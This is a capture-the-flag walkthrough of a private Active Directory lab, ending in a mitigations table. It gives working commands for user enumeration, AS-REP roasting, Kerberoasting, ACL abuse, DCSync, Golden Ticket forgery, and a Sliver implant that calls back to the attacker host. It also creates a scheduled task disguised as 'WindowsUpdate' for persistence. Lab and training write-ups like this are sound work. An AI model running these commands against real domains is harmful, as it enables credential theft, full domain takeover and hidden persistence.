  # Y4SSER AD Lab Walkthrough

  | | |
  |---|---|
  | **Author** | 0xY4SSER |
  | **Difficulty** | Easy |
  | **Domain** | `esi-sba.cys` |
  | **Flags** | 3 |

  ## Contents

  - [Engagement Scope](#engagement-scope)
  - [Phase 0 - Network Reconnaissance](#phase-0---network-reconnaissance)
  - [Phase 1 - Username Enumeration](#phase-1---username-enumeration)
  - [Phase 2 - AS-REP Roasting](#phase-2---as-rep-roasting)
  - [Phase 3 - Initial Foothold (Flag 1)](#phase-3---initial-foothold-flag-1)
  - [Phase 4 - Domain Enumeration & ACL Abuse (Flag 2)](#phase-4---domain-enumeration--acl-abuse-flag-2)
  - [Phase 5 - WriteSPN Abuse & Kerberoasting](#phase-5---writespn-abuse--kerberoasting)
  - [Phase 6 - DCSync](#phase-6---dcsync)
  - [Phase 7 - Golden Ticket & Domain Compromise (Flag 3)](#phase-7---golden-ticket--domain-compromise-flag-3)
  - [Phase 8 - C2 & Persistence (Sliver)](#phase-8---c2--persistence-sliver)
  - [Credentials Obtained](#credentials-obtained)
  - [Flags Captured](#flags-captured)
  - [Attack Chain Summary](#attack-chain-summary)
  - [Mitigations](#mitigations)

  ---

  ## Engagement Scope

  | Host | IP | Role |
  |---|---|---|
  | Attacker | `192.168.122.1` | Kali Linux |
  | DC01 | `192.168.122.10` | Domain Controller |
  | WS01 | `192.168.122.20` | Workstation |

  Network range: `192.168.122.0/24`

  ![Lab architecture](figures/env_setup.png)

  ![Attack plan - 0 of 9 phases complete](figures/pipeline0.png)

  ---

  ## Phase 0 - Network Reconnaissance

  ### Host Discovery

  ```bash
  nmap -sn 192.168.122.0/24
  ```

  ![Host discovery](screenshots/01_host_discovery.png)

  Three hosts identified:

  | IP | Host |
  |---|---|
  | `192.168.122.10` | `DC01.esi-sba.cys` |
  | `192.168.122.20` | `WS01` |
  | `192.168.122.1` | Attacker (Kali) |

  ### Port Scan - DC01

  ```bash
  nmap -sC -sV -p- 192.168.122.10 -T4 -oN scans/dc01.txt
  ```

  ![Nmap DC01](screenshots/02_nmap_dc01.png)

  Key ports:

  | Port | Service | Note |
  |---|---|---|
  | 88 | Kerberos | Domain Controller confirmed |
  | 135 | RPC | |
  | 389 | LDAP | |
  | 445 | SMB | |
  | 3268 | Global Catalog | |
  | 5985 | WinRM | |

  ### Port Scan - WS01

  ```bash
  nmap -sC -sV -p- 192.168.122.20 -T4 -oN scans/ws01.txt
  ```

  ![Nmap WS01](screenshots/03_nmap_ws01.png)

  Key ports:

  | Port | Service | Note |
  |---|---|---|
  | 445 | SMB | |
  | 5985 | WinRM | Remote access possible with valid credentials |

  ---

  ## Phase 1 - Username Enumeration

  With no credentials, we probe the KDC to discover valid domain accounts. The KDC
  responds differently to valid versus invalid usernames - `kerbrute` exploits this
  behaviour to enumerate accounts without authenticating.

  ```bash
  kerbrute userenum /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt \
    --dc 192.168.122.10 -d esi-sba.cys
  ```

  ![Kerbrute user enumeration](screenshots/04_kerbrute_enum.png)

  Valid accounts discovered:

  - `rbob.smith@esi-sba.cys`
  - `administrator@esi-sba.cys`

  ![Attack progress - 2 of 9 phases complete](figures/pipeline1.png)

  ---

  ## Phase 2 - AS-REP Roasting

  With valid usernames and zero credentials, we check whether Kerberos
  pre-authentication is disabled for a user. If it is, the KDC returns an AS-REP
  encrypted with that user's password hash - crackable offline, without ever
  authenticating to the domain.

  ![AS-REP roasting](figures/as-rep.png)

  ```bash
  impacket-GetNPUsers esi-sba.cys/rbob.smith \
    -dc-ip 192.168.122.10 -no-pass
  ```

  ![AS-REP hash for rbob.smith](screenshots/05_asrep_hash.png)

  A Kerberos AS-REP hash is returned for `rbob.smith`. Crack it offline:

  ```bash
  hashcat -m 18200 '<hash>' /usr/share/wordlists/rockyou.txt
  ```

  ![Hashcat - rbob password cracked](screenshots/06_hashcat_password_cracked.png)


  Credentials obtained:

  | Account | Password |
  |---|---|
  | `rbob.smith` | `[redacted by 0xY4SSER]` |

  ---

  ## Phase 3 - Initial Foothold (Flag 1)

  WS01 exposes **WinRM on port `5985`**. Using the credentials obtained in Phase 2, we
  connect directly to the workstation - no exploit is needed, the credential alone
  buys a remote PowerShell session.

  ```bash
  evil-winrm -i 192.168.122.20 -u rbob.smith -p '[redacted by 0xY4SSER]'
  ```

  ```
  Info: Establishing connection to remote endpoint

  *Evil-WinRM* PS C:\Users\rbob.smith\Documents>
  ```

  We land as `rbob.smith` on WS01. **FLAG1** is waiting on the user's Desktop:

  ```powershell
  type C:\Users\rbob.smith\Desktop\flag.txt
  ```

  ```
  FLAG1: Y4SSER{[redacted by 0xY4SSER]}
  ```

  ![WinRM foothold on WS01](screenshots/07_winrm_foothold.png)

  ![Attack progress - 4 of 9 phases complete](figures/pipeline2.png)

  ---

  ## Phase 4 - Domain Enumeration & ACL Abuse (Flag 2)

  ### BloodHound Collection

  With a foothold as `rbob.smith`, we collect AD data to map privilege paths across
  the domain.

  ```bash
  bloodhound-python -u rbob.smith -p '[redacted by 0xY4SSER]' \
    -d esi-sba.cys -ns 192.168.122.10 -c All --zip
  ```

  ![BloodHound collection](screenshots/08_bloodhound_collection.png)

  Import the zip into BloodHound, search for `rbob.smith`, click the node and inspect
  **Outbound Object Control** - `WriteDacl` over `yasser.tioursi` is immediately
  visible.

  ![BloodHound - WriteDacl on yasser.tioursi](screenshots/09_bloodhound_writedacl.png)

  ### WriteDACL Abuse

  `WriteDacl` allows modifying an object's permissions. We grant ourselves
  `GenericAll` over `yasser.tioursi`, then reset their password.

  ![WriteDACL abuse](figures/acl-abuse.png)

  ```bash
  bloodyAD -u rbob.smith -p '[redacted by 0xY4SSER]' -d esi-sba.cys \
    --host 192.168.122.10 add genericAll yasser.tioursi rbob.smith

  bloodyAD -u rbob.smith -p '[redacted by 0xY4SSER]' -d esi-sba.cys \
    --host 192.168.122.10 set password yasser.tioursi 'Hacked123!'
  ```

  ![WriteDACL abuse - GenericAll granted and password reset](screenshots/10_writedacl_abuse.png)

  ### Foothold as yasser.tioursi

  With the password reset, the second account is ours:

  ```bash
  evil-winrm -i 192.168.122.20 -u yasser.tioursi -p 'Hacked123!'
  ```

  ```powershell
  type C:\Users\yasser.tioursi\Desktop\flag.txt
  ```

  ```
  FLAG2: Y4SSER{[redacted by 0xY4SSER]}
  ```

  ![Evil-WinRM as yasser.tioursi](screenshots/11_evilwinrm_yasser.png)

  ![Attack progress - 5 of 9 phases complete](figures/pipeline3.png)

  ---

  ## Phase 5 - WriteSPN Abuse & Kerberoasting

  ### BloodHound Collection

  We rerun BloodHound with `yasser.tioursi` credentials to discover new privilege
  paths.

  ```bash
  bloodhound-python -u yasser.tioursi -p 'Hacked123!' \
    -d esi-sba.cys -ns 192.168.122.10 -c All --zip
  ```

  ![BloodHound collection as yasser.tioursi](screenshots/12_bloodhound_collection2.png)

  Import the zip, search for `yasser.tioursi`, inspect **Outbound Object Control** -
  `WriteSPN` over `svc_web` is visible.

  ![BloodHound - WriteSPN on svc_web](screenshots/13_bloodhound_writespn.png)

  ### WriteSPN Abuse -> Kerberoasting

  `WriteSPN` allows adding a Service Principal Name to any account. We add an SPN to
  `svc_web`, making it Kerberoastable, then request and crack its TGS offline.

  ![WriteSPN abuse and Kerberoasting](figures/kerberoasting.png)

  Add SPN:

  ```bash
  bloodyAD -u yasser.tioursi -p 'Hacked123!' -d esi-sba.cys \
    --host 192.168.122.10 set object svc_web servicePrincipalName \
    -v 'HTTP/webserver.esi-sba.cys'
  ```

  ![WriteSPN abuse - SPN added to svc_web](screenshots/14_writespn_abuse.png)

  Request TGS:

  ```bash
  impacket-GetUserSPNs esi-sba.cys/yasser.tioursi:'Hacked123!' \
    -dc-ip 192.168.122.10 -request
  ```

  ![Kerberoast - TGS hash for svc_web](screenshots/15_kerberoast_hash.png)

  Crack offline:

  ```bash
  hashcat -m 13100 '<hash>' /usr/share/wordlists/rockyou.txt
  ```

  ![Hashcat - svc_web cracked](screenshots/16_hashcat_svcweb_cracked.png)

  Credentials obtained:

  | Account | Password |
  |---|---|
  | `svc_web` | `[redacted by 0xY4SSER]` |

  ![Attack progress - 6 of 9 phases complete](figures/pipeline4.png)

  ---

  ## Phase 6 - DCSync

  ### BloodHound Collection

  We rerun BloodHound with `svc_web` credentials to discover new privilege paths.

  ```bash
  bloodhound-python -u svc_web -p '[redacted by 0xY4SSER]' \
    -d esi-sba.cys -ns 192.168.122.10 -c All --zip
  ```

  ![BloodHound collection as svc_web](screenshots/17_bloodhound_collection3.png)

  Import the zip, search for `svc_web`, inspect **Outbound Object Control** -
  `GetChanges` and `GetChangesAll` over the domain are visible.

  ![BloodHound - DCSync rights on svc_web](screenshots/18_bloodhound_dcsync.png)

  ### DCSync Attack

  `GetChanges` + `GetChangesAll` together grant DCSync capability - we impersonate a
  Domain Controller and pull every password hash from the domain.

  ![DCSync](figures/dc-sync.png)

  ```bash
  impacket-secretsdump esi-sba.cys/svc_web:'[redacted by 0xY4SSER]'@192.168.122.10
  ```

  ![DCSync - all hashes dumped](screenshots/19_dcsync.png)

  Extracted:

  | Item | Value |
  |---|---|
  | `krbtgt` hash | `[redacted by 0xY4SSER]` |
  | Domain SID | `S-1-5-21-2612707758-2793134578-2432694574` |

  The domain SID can also be recovered independently:

  ```bash
  impacket-lookupsid esi-sba.cys/svc_web:'[redacted by 0xY4SSER]'@192.168.122.10
  ```

  ![Domain SID enumeration](screenshots/20_lookupsid.png)

  ![Attack progress - 7 of 9 phases complete](figures/pipeline5.png)

  ---

  ## Phase 7 - Golden Ticket & Domain Compromise (Flag 3)

  With the `krbtgt` hash and the domain SID, we forge a **Golden Ticket** - a valid TGT
  signed with the `krbtgt` key, granting Administrator access to any resource in the
  domain, indefinitely.

  ![Golden Ticket](figures/golden-ticket.png)

  Forge the ticket:

  ```bash
  impacket-ticketer -nthash '[redacted by 0xY4SSER]' \
    -domain-sid S-1-5-21-2612707758-2793134578-2432694574 \
    -domain esi-sba.cys Administrator
  ```

  ![Golden Ticket forged](screenshots/21_golden_ticket.png)

  Use the ticket:

  ```bash
  export KRB5CCNAME=Administrator.ccache
  impacket-psexec esi-sba.cys/Administrator@DC01.esi-sba.cys -k -no-pass
  ```

  ```cmd
  type C:\Users\Administrator\Desktop\flag.txt
  ```

  ```
  FLAG3: Y4SSER{[redacted by 0xY4SSER]}
  ```

  ![SYSTEM on DC01](screenshots/22_psexec_dc01.png)

  ![Attack progress - 8 of 9 phases complete](figures/pipeline6.png)

  ---
        
  ## Phase 8 - C2 & Persistence (Sliver)

  ![C2 and scheduled task persistence](figures/c2.png)

  ### Setup Sliver Listener

  On Kali, start an mTLS listener:

  ```
  [127.0.0.1] sliver > mtls --lport 8888
  ```

  ![Sliver mTLS listener](screenshots/23_sliver_listener.png)

  ### Generate Windows Implant

  ```
  [127.0.0.1] sliver > generate --mtls 192.168.122.1:8888 --os windows --arch amd64 --save /tmp/implant.exe 
  ```

  ![Implant generated](screenshots/24_sliver_implant.png)

  ### Deploy Implant on DC01

  Upload via `evil-winrm` using the Administrator NTLM hash:

  ```bash
  evil-winrm -i DC01.esi-sba.cys -u Administrator -H '[redacted by 0xY4SSER]'
  ```

  ```powershell 
  upload /tmp/implant.exe
  ```

  ![Implant uploaded to DC01](screenshots/25_sliver_upload.png)

  Execute the implant:

  ```powershell
  & C:\Users\Administrator.DC01\Documents\implant.exe
  ```

  ### Session Established

  ```
  [127.0.0.1] sliver > sessions
  ```

  ![Sliver session from DC01](screenshots/26_sliver_session.png)

  ### Persistence via Scheduled Task  

  Interact with the session and create a scheduled task that runs the implant every 5
  minutes as SYSTEM - it survives reboots and session drops:

  ```
  [127.0.0.1] sliver > use <session-id>

  [127.0.0.1] sliver (FUNDAMENTAL_NUMISMATIST) > execute -o schtasks /create /tn "WindowsUpdate" /tr "C:\Users\Administrator.DC01\Documents\implant.exe" /sc minute /mo 5 /ru SYSTEM /f
  ```

  ![Scheduled task created](screenshots/27_scheduled_task.png)

  ### Verify Persistence

  Reboot DC01:

  ```
  [127.0.0.1] sliver (FUNDAMENTAL_NUMISMATIST) > execute -o shutdown /r /t 0
  ```

  Wait about 5 minutes, then check:

  ```
  [127.0.0.1] sliver > sessions
  ```

  ![Session reconnected after reboot](screenshots/28_sliver_reconnect.png)

  The session reconnects on its own - persistence confirmed.

  ![Attack progress - 9 of 9 phases complete](figures/pipeline7.png)

  ---

  ## Credentials Obtained

  | # | Account | Password | Source |
  |---|---|---|---|
  | 1 | `ESI-SBA\rbob.smith` | `[redacted by 0xY4SSER]` | AS-REP roast → hashcat |
  | 2 | `ESI-SBA\yasser.tioursi` | `Hacked123!` | WriteDACL abuse |
  | 3 | `ESI-SBA\svc_web` | `[redacted by 0xY4SSER]` | Kerberoast → hashcat |
  | 4 | `ESI-SBA\Administrator` | Golden Ticket | `krbtgt` hash |

  ---

  ## Flags Captured

  | # | Flag | Host | How |
  |---|---|---|---|
  | 1 | `Y4SSER{[redacted by 0xY4SSER]}` | WS01 | WinRM as `rbob.smith` → `Desktop\flag.txt` |
  | 2 | `Y4SSER{[redacted by 0xY4SSER]}` | WS01 | WinRM as `yasser.tioursi` → `Desktop\flag.txt` |
  | 3 | `Y4SSER{[redacted by 0xY4SSER]}` | DC01 | Golden Ticket → SYSTEM → `Desktop\flag.txt` |

  ---

  ## Attack Chain Summary

  | # | Stage | Technique | Yields |
  |---|---|---|---|
  | 1 | Enumeration | `kerbrute userenum` against the KDC | valid account `rbob.smith` |
  | 2 | Initial access | AS-REP roast (`GetNPUsers`) then `hashcat -m 18200` | `rbob.smith` password |
  | 3 | Foothold | `evil-winrm` to WS01 as `rbob.smith` | **FLAG 1** |
  | 4 | ACL abuse | BloodHound shows `WriteDACL`; grant `GenericAll` on `yasser.tioursi` | control over a second account |
  | 5 | Foothold | reset `yasser.tioursi` password, `evil-winrm` | **FLAG 2** |
  | 6 | SPN abuse | BloodHound shows `WriteSPN`; add an SPN to `svc_web` | `svc_web` becomes Kerberoastable |
  | 7 | Kerberoasting | `GetUserSPNs -request` then `hashcat -m 13100` | `svc_web` password |
  | 8 | Domain | BloodHound shows `GetChanges` + `GetChangesAll`; `secretsdump` | `krbtgt` hash |
  | 9 | Domain compromise | Golden Ticket (`ticketer`) then `psexec` to DC01 | **FLAG 3**, SYSTEM on DC01 |
  | 10 | Persistence | Sliver mTLS implant + scheduled task every 5 min | access survives reboot |

  ```
  Enumeration -> Initial access -> ACL abuse -> SPN abuse -> Kerberoast -> DCSync -> Golden Ticket -> Persistence
  ```

  ---

  ## Mitigations

  | Attack | Fix |
  |---|---|
  | AS-REP Roast | Enable Kerberos pre-authentication on all accounts |
  | WriteDACL abuse | Audit and restrict ACL delegations on privileged objects |
  | WriteSPN abuse | Restrict `WriteSPN` / `servicePrincipalName` write rights |
  | Kerberoasting | Use gMSA for service accounts and enforce strong passwords |
  | DCSync | Restrict replication rights (`GetChanges`, `GetChangesAll`) to Domain Controllers only |
  | Golden Ticket | Rotate the `krbtgt` password twice and monitor anomalous TGT usage |
  | C2 persistence | Monitor scheduled-task creation and deploy EDR on servers |

  ![Mitigations](figures/mitigations.png)

<p align="center">
  <img src="figures/thank_u.png" alt="Thank you">
</p>





<div align="center">

## Made with 🩸 by Yasser Tioursi

</div>
